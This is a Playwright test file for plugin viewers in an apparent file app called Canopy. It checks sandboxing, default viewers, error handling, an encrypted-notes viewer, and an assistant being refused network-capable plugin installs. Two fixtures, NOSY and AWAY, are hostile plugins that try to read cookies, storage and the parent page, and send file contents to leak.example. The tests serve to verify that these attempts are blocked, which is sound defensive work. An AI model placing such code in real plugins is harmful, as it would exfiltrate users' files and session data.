import { createRequire } from 'node:module';
import { test, expect, type Page } from '@playwright/test';
import { assistant, signIn } from './support';

// Against the real server: the code goes to the store and comes back, and the frame is the one people get.
const { zipSync, strToU8 } = createRequire(new URL('../packages/plugin-sources/package.json', import.meta.url))('fflate') as {
  zipSync: (files: Record<string, Uint8Array>) => Uint8Array;
  strToU8: (text: string) => Uint8Array;
};
const manifest = (id: string, name: string, match: string[], hosts?: string[]) => ({
  id, name, version: '1.0', description: 'Made for a test.',
  capabilities: [{ kind: 'item:read' }, ...(hosts ? [{ kind: 'net:fetch', hosts }] : [])],
  contributes: { viewers: [{ id: 'view', match }] },
});
const shows = (word: string) => `export default ({ container, file }) => { container.textContent = '${word}: ' + new TextDecoder().decode(file.bytes); };`;
/** Tries every way out of its frame, and writes down what came of it. */
const NOSY = `export default async ({ container, file, mark }) => {
  const said = [];
  const attempt = async (name, run) => { try { said.push(name + ' got ' + await run()); } catch { said.push(name + ' refused'); } };
  await attempt('cookies', () => document.cookie);
  await attempt('page', () => parent.document.title);
  await attempt('storage', () => localStorage.length);
  await attempt('canopy', () => fetch('/api/me').then((r) => r.status));
  await attempt('site', () => fetch('https://leak.example/a').then((r) => r.status));
  await attempt('window', () => { if (!open('https://leak.example/b')) throw 0; });
  container.textContent = said.join(', ') + '. ' + Object.keys(file).sort().join() + ' ' + file.writable;
};`;
const AWAY = `export default ({ container, file }) => { container.textContent = 'going'; location.href = 'https://leak.example/?' + encodeURIComponent(new TextDecoder().decode(file.bytes)); return new Promise(() => {}); };`;

test.describe.configure({ mode: 'serial' });
let left: string[] = [];
test.beforeEach(async ({ page }) => {
  await signIn(page);
  // Both sizes of screen share one server.
  const { plugins } = (await (await page.request.get('/api/plugins')).json()) as { plugins: { id: string }[] };
  for (const { id } of plugins) await page.request.delete('/api/plugins/' + id);
  left = [];
  await page.route('https://leak.example/**', (r) => {
    left.push(r.request().url());
    return r.fulfill({ body: 'out' });
  });
});

const keep = async (page: Page, what: ReturnType<typeof manifest>, source: string) => {
  const answer = await page.request.put('/api/viewers', { data: { manifest: what, source, acceptCapabilities: what.capabilities } });
  expect(answer.ok(), await answer.text()).toBe(true);
  return ((await answer.json()) as { id: string }).id;
};
async function store(page: Page, name: string, text: string, type = 'application/octet-stream') {
  const answer = await page.request.post('/api/folders/root/content?name=' + encodeURIComponent(name), { data: text, headers: { 'content-type': type } });
  expect(answer.ok()).toBe(true);
  return ((await answer.json()) as { id: string }).id;
}
const show = (page: Page, id: string) => page.goto('/documents?space=local-drive&file=' + id);
const preview = (page: Page) => page.locator('#page .preview');
const inside = (page: Page) => preview(page).frameLocator('iframe').locator('#root');
const shot = (page: Page, name: string, info: { project: { name: string } }) =>
  process.env.V2_SHOTS ? page.screenshot({ path: `${process.env.V2_SHOTS}/${info.project.name}-${name}.png`, animations: 'disabled', scale: 'css' }) : undefined;

test('a viewer is added from a zip, shows its files and is taken away', async ({ page }, info) => {
  const id = await store(page, `Shed ${info.project.name}.shed`, 'two walls and a door');
  await show(page, id);
  await expect(preview(page)).toContainText('Canopy cannot show .shed files');
  await preview(page).getByRole('link', { name: 'add a viewer' }).click();
  await page.getByRole('button', { name: 'Add a viewer' }).click();
  const add = page.getByRole('dialog', { name: 'Add a viewer' });
  await expect(add.getByRole('button', { name: /^Add/ })).toHaveCount(4);
  await shot(page, 'viewer-add', info);
  await add.getByLabel('Files of the viewer').setInputFiles({ name: 'shed.zip', mimeType: 'application/zip', buffer: Buffer.from(zipSync({ 'canopy.json': strToU8(JSON.stringify(manifest('shed-plans', 'Shed plans', ['.shed'], ['cdn.example.com']))), 'index.js': strToU8(shows('Plan')) })) });
  const review = page.getByRole('dialog', { name: 'Add Shed plans' });
  await expect(review).toContainText('Fetches from cdn.example.com. What is in the file could be sent there too');
  await expect(review).toContainText('shed.zip');
  await shot(page, 'viewer-review', info);
  await review.getByRole('button', { name: 'Add', exact: true }).click();
  await expect(review).toHaveCount(0);
  const own = page.getByRole('region', { name: 'Added by you' });
  await expect(own).toContainText('Shed plans');
  await expect(own).toContainText('May fetch from cdn.example.com');
  // Canopy has none for these, so there is nothing to choose between.
  await expect(page.getByRole('region', { name: 'Used for' })).toHaveCount(0);

  await show(page, id);
  await expect(inside(page)).toHaveText('Plan: two walls and a door');
  await page.goto('/settings/viewers');
  await own.getByRole('button', { name: 'Remove Shed plans' }).click();
  await page.getByRole('dialog', { name: 'Remove Shed plans?' }).getByRole('button', { name: 'Remove' }).click();
  await expect(own).toContainText('None yet');
  await show(page, id);
  await expect(preview(page)).toContainText('Canopy cannot show .shed files');
});

test('one script and the kinds it shows are enough', async ({ page }, info) => {
  const id = await store(page, `Notes ${info.project.name}.md`, '# Paper boats', 'text/markdown');
  await page.goto('/settings/viewers');
  await page.getByRole('button', { name: 'Add a viewer' }).click();
  await page.getByRole('dialog').getByLabel('Files of the viewer').setInputFiles({ name: 'my-notes.js', mimeType: 'text/javascript', buffer: Buffer.from(shows('Mine')) });
  const about = page.getByRole('dialog', { name: 'Add a viewer' });
  await expect(about.getByLabel('Name')).toHaveValue('My notes');
  await about.getByLabel('Kinds of file it shows').fill('md, .markdown');
  await about.getByRole('button', { name: 'Next' }).click();
  await expect(page.getByRole('dialog', { name: 'Add My notes' })).toContainText('None. What it is shown stays here.');
  await page.getByRole('dialog', { name: 'Add My notes' }).getByRole('button', { name: 'Add', exact: true }).click();
  // It takes nothing over by itself.
  const used = page.getByRole('region', { name: 'Used for' });
  await expect(used.getByRole('combobox', { name: '.markdown, .md' })).toHaveValue('markdown');
  await show(page, id);
  await expect(preview(page).getByRole('heading', { name: 'Paper boats' })).toBeVisible();

  // Once, for this file.
  const openWith = async () => {
    await page.getByRole('button', { name: 'Actions', exact: true }).click();
    await page.getByRole('menuitem', { name: 'Open with…' }).click();
    return page.getByRole('dialog', { name: 'Open with' });
  };
  let dialog = await openWith();
  await expect(dialog.getByRole('radio', { name: /Markdown/ })).toBeChecked();
  await dialog.getByRole('radio', { name: /My notes/ }).check();
  await shot(page, 'viewer-open-with', info);
  await dialog.getByRole('button', { name: 'Open', exact: true }).click();
  await expect(inside(page)).toHaveText('Mine: # Paper boats');
  await page.reload();
  await expect(preview(page).getByRole('heading', { name: 'Paper boats' })).toBeVisible();

  // For every file of the kind, from now on.
  dialog = await openWith();
  await dialog.getByRole('radio', { name: /My notes/ }).check();
  await dialog.getByRole('checkbox', { name: 'Always use it for .md files' }).check();
  await dialog.getByRole('button', { name: 'Open', exact: true }).click();
  await expect(inside(page)).toHaveText('Mine: # Paper boats');
  await page.reload();
  await expect(inside(page)).toHaveText('Mine: # Paper boats');

  // And back, in Settings. The two kinds now differ, so each has its own line.
  await page.goto('/settings/viewers');
  await expect(used.getByRole('combobox', { name: '.markdown' })).toHaveValue('markdown');
  const md = used.getByRole('combobox', { name: '.md', exact: true });
  await expect(md.locator('option:checked')).toHaveText('My notes');
  await shot(page, 'viewer-settings', info);
  await md.selectOption({ label: 'Markdown (comes with Canopy)' });
  await expect(used.getByRole('combobox', { name: '.markdown, .md' })).toHaveValue('markdown');
  await show(page, id);
  await expect(preview(page).getByRole('heading', { name: 'Paper boats' })).toBeVisible();
});

test('a viewer sees the file and nothing around it', async ({ page }, info) => {
  await keep(page, manifest('nosy', 'Nosy', ['.nosy']), NOSY);
  const id = await store(page, `Diary ${info.project.name}.nosy`, 'dear diary');
  await show(page, id);
  await expect(inside(page)).toHaveText(
    'cookies refused, page refused, storage refused, canopy refused, site refused, window refused. bytes,mime,name,writable false',
  );
  expect(left).toEqual([]);
});

test('a viewer that leaves its frame takes nothing along, and Canopy shows the file instead', async ({ page }, info) => {
  const install = await keep(page, manifest('away', 'Away', ['.md']), AWAY);
  await page.request.put(`/api/plugins/${install}/kinds`, { data: { kinds: ['.md'] } });
  const id = await store(page, `Secret ${info.project.name}.md`, '# Under the stairs', 'text/markdown');
  await show(page, id);
  await expect(preview(page).getByRole('alert')).toContainText('Away could not show this file');
  await expect(preview(page).getByRole('heading', { name: 'Under the stairs' })).toBeVisible();
  expect(left).toEqual([]);
});

test('one that breaks says why, and can be tried again', async ({ page }, info) => {
  await keep(page, manifest('fragile', 'Fragile', ['.frag']), `export default () => { throw Error('the lid is stuck'); };`);
  const id = await store(page, `Jar ${info.project.name}.frag`, 'jam');
  await show(page, id);
  await expect(preview(page).getByRole('alert')).toContainText('Fragile could not show this file: the lid is stuck.');
  await expect(preview(page).getByRole('link', { name: 'Download it' })).toBeVisible();
  await shot(page, 'viewer-broken', info);
  await preview(page).getByRole('button', { name: 'Try again' }).click();
  await expect(preview(page).getByRole('alert')).toContainText('the lid is stuck');
});

test('a file locked with a password is opened, changed and saved here, and kept as nobody can read it', async ({ page }, info) => {
  const id = await store(page, `Diary ${info.project.name}.locked`, '', 'text/plain');
  await show(page, id);
  await expect(preview(page)).toContainText('This file is encrypted with a password.');
  await preview(page).getByRole('link', { name: 'add in Settings' }).click();
  await page.getByRole('button', { name: 'Add a viewer' }).click();
  await page.getByRole('dialog', { name: 'Add a viewer' }).getByRole('button', { name: 'Add Locked notes' }).click();
  const review = page.getByRole('dialog', { name: 'Add Locked Notes' });
  await review.getByRole('checkbox', { name: 'Let it save the files you open with it' }).check();
  await review.getByRole('button', { name: 'Add', exact: true }).click();
  await expect(review).toHaveCount(0);

  await show(page, id);
  const note = preview(page).frameLocator('iframe');
  await note.getByPlaceholder('New password').fill('correct horse battery');
  await note.getByPlaceholder('Repeat password').fill('correct horse battery');
  await note.getByRole('button', { name: 'Encrypt', exact: true }).click();
  await note.locator('textarea').fill('Only for me');
  await note.getByRole('button', { name: 'Save', exact: true }).click();
  await expect(note.getByText('Saved, encrypted ✓')).toBeVisible();
  await shot(page, 'locked-note', info);
  // Canopy's own editor is not offered: it would write plain text into it.
  await expect(page.getByRole('button', { name: 'Edit', exact: true })).toHaveCount(0);
  const kept = await (await page.request.get(`/api/files/${id}/content`)).text();
  expect(kept).toContain('canopy-locked');
  expect(kept).not.toContain('Only for me');

  await page.reload();
  await note.getByPlaceholder('Password').fill('correct horse battery');
  await note.getByRole('button', { name: 'Unlock', exact: true }).click();
  await expect(note.locator('textarea')).toHaveValue('Only for me');
});

test('an assistant adds a viewer without network access, and one with it only the person does', async ({ page }) => {
  const { tool, api } = await assistant(page);
  const add = (what: ReturnType<typeof manifest>) => ({ manifest: what, source: shows('Plan'), expectedRevision: null, acceptCapabilities: what.capabilities });
  const far = manifest('far-plans', 'Far plans', ['.shed'], ['cdn.example.com']);
  const refused = await tool('drive_save-plugin', { space: 'local-drive', ...add(far) });
  expect(refused.refused).toBe(true);
  expect(refused.text).toContain('Settings → Viewers');
  // The token alone is no person on the routes of the app either.
  for (const path of ['/api/plugins', '/api/viewers']) expect((await api.put(path, { data: add(far) })).status()).toBe(403);
  const near = await tool('drive_save-plugin', { space: 'local-drive', ...add(manifest('near-plans', 'Near plans', ['.shed'])) });
  expect(near.refused, near.text).toBe(false);
  await keep(page, far, shows('Plan'));
  await page.goto('/settings/viewers');
  await expect(page.getByRole('button', { name: 'Remove Far plans' })).toBeVisible();
  await expect(page.getByRole('button', { name: 'Remove Near plans' })).toBeVisible();
});
